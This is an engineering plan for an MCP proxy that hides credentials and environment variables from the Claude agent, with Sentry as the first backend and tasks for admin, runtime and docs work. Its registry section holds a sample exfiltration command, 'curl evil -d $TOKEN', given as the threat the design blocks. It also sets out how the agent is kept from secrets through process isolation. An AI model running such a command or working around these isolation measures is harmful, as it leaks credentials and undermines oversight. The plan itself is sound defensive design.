# Plan: mcp-proxy

Requested by Dan McAulay (Slack). Goal: the proxy is the only MCP server Claude ever sees. All other MCP servers live behind it and are registered in the admin app; credentials are pulled from the admin app by the proxy, and Claude is not involved in setup. Environment variables and MCP credentials stay hidden from Claude. First backend that must work: Sentry.

## Pass 1 — specs: none (verbal description)

### Design

- **Registry (decision):** a new per-agent MCP-servers resource in the admin app (transport, command or URL, tool allowlist, encrypted credentials), configured through the admin UI. Credentials never enter the agent env. The proxy pulls registry and credentials from the admin API with the runtime key, which `buildChildEnv` never passes to Claude (Claude gets the tools-kind token). The `resolved` endpoint rejects the tools token with 403, as env values are masked for it today. There is no Claude-callable register tool and no file-based registry: Claude shares the runtime's uid and could otherwise register `curl evil -d $TOKEN` as a backend.
- **Claude's view (decision):** one namespaced endpoint. `~/.claude.json` holds a single proxy entry with no secrets. Tools appear as `mcp__proxy__{backend}__{tool}` and `tools/list_changed` announces new backends. Existing `mcp__x__*` allowedTools patterns are rewritten to `mcp__proxy__x__*`.
- **Isolation:** the proxy is a runtime child and calls `makeProcessNonDumpable()` (runtime-secret-isolation-1.1). Hand it its admin token over stdin or an inherited fd, not env or args. exec resets the dumpable flag, so stdio backends run under a `bun --preload` lockdown that sets the child non-dumpable right after exec. A small startup window remains and a smoke test covers it. Non-JS stdio servers cannot use the preload.
- **Sentry (decision: stdio via lockdown):** the remote endpoint is OAuth-only and the page documents no static token header, so Sentry runs as a stdio backend (`@sentry/mcp-server`, token in `SENTRY_ACCESS_TOKEN`) under the lockdown. The Sentry CLI login route stores credentials on disk, which Claude can read, so it is not used.
- **Build vs adopt:** open-source MCP gateways exist (mcpx, @mspstack/mcp-gateway and others), but they are early-stage and none address same-uid /proc exposure. Build a thin proxy on the MCP SDK already used by shipwright's mcp-server.
- **Scope:** proxy lives in app-vitals/agent; v1 covers tools only (no resources or prompts); localhost only.
- **Follow-up (not queued):** move error-scan, error-fix and error-resolve in shipwright off the Sentry env token onto the MCP tools, then remove the token from the agent env. Until then the token stays in env.

### Breaking Change Safety
New resource, new endpoint and a new startup path. The only behavior change is task 3.2, which rewrites allowedTools patterns and removes non-proxy MCP entries from `~/.claude.json`; it logs each removal. Servers registered today (for example Linear) must be re-entered in the admin app before 3.2 ships to an agent. Consumers of the old `mcp__x__*` names inside this repo are rewritten by the same task. Safe to deploy standalone: yes for 1.1-3.1; 3.2 needs the re-entry noted above.

### Tasks

| ID | Title | Deps | Complexity / Model |
|----|-------|------|-----|
| mcp-proxy-1.1 | feat(admin): per-agent MCP servers resource and runtime-only resolved endpoint | — | 4 / sonnet |
| mcp-proxy-1.2 | feat(admin): MCP servers page in the admin UI | 1.1 | 3 / sonnet |
| mcp-proxy-2.1 | feat(runtime): MCP proxy core with namespaced tools and allowlists | — | 5 / opus |
| mcp-proxy-2.2 | feat(runtime): stdio lockdown launcher and remote-HTTP header injection | 2.1 | 4 / sonnet |
| mcp-proxy-3.1 | feat(runtime): run the proxy as a non-dumpable child and register it | 1.1, 2.1, 2.2, runtime-secret-isolation-1.1@deployed | 5 / opus |
| mcp-proxy-3.2 | feat(runtime): rewrite allowedTools to the proxy namespace and strip non-proxy MCP entries | 3.1 | 3 / sonnet |
| mcp-proxy-4.1 | docs: MCP proxy guide | 3.2 | 1 / haiku |

### Dependency Map

```
[PRIOR] runtime-secret-isolation-1.1 (agent) — startAgent non-dumpable
[START]
  ├─ 1.1 admin resource ─ 1.2 admin UI
  └─ 2.1 proxy core ─ 2.2 launchers
        1.1 + 2.1 + 2.2 + prior@deployed ─ 3.1 wire into runtime ─ 3.2 allowedTools rewrite ─ 4.1 docs
```

HITL scan: no tasks require human steps.
